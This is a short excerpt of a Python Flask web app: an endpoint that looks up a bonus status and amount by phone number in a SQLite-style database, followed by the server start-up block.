@app.route('/api/check-bonus-status', methods=['GET'])
def check_bonus_status():
    phone = request.args.get('phone', '').strip()
    if not phone:
        return {'status': 'normal'}, 400

    conn = get_db()
    _bonus_ensure_column(conn)
    row = conn.execute(
        "SELECT a.bonus_amount, us.status FROM applications a "
        "LEFT JOIN user_status us ON us.record_id = a.id "
        "WHERE a.phone = ? AND a.source = 'Bonus' ORDER BY a.id DESC LIMIT 1",
        (phone,)
    ).fetchone()
    conn.close()

    status = (row['status'] or '') if row else ''
    if not status.startswith('bonus_'):
        return {'status': 'normal'}
    return {'status': status, 'bonus_amount': int(row['bonus_amount'] or 0)}


# ── Run ──
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    app.run(host='0.0.0.0', port=port, debug=False)
